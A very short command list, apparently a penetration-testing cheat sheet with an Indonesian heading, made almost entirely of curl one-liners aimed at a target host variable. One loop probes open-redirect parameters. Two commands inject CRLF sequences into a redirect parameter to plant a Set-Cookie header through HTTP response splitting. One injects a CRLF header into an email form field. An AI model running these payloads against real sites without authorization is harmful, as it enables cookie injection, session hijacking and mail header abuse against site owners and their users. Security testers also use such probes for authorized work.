# Dork (≤25 baris)
- `for p in to= next= return= redirect= url=; do printf "%s " $p; curl -s -o /dev/null -w "%{http_code}\n" "http://$H/?$p=/x"; done`
- `curl -s -D- -o /dev/null "http://$H/?to=/x%0d%0aSet-Cookie:t%3D1"`
- `curl -s -D- -o /dev/null "http://$H/?to=/x%0aSet-Cookie:t%3D2"`
- `curl -s -D- -o /dev/null "http://$H/mail.php" -d 'email=a@b.c%0d%0aX-Uji:1'`
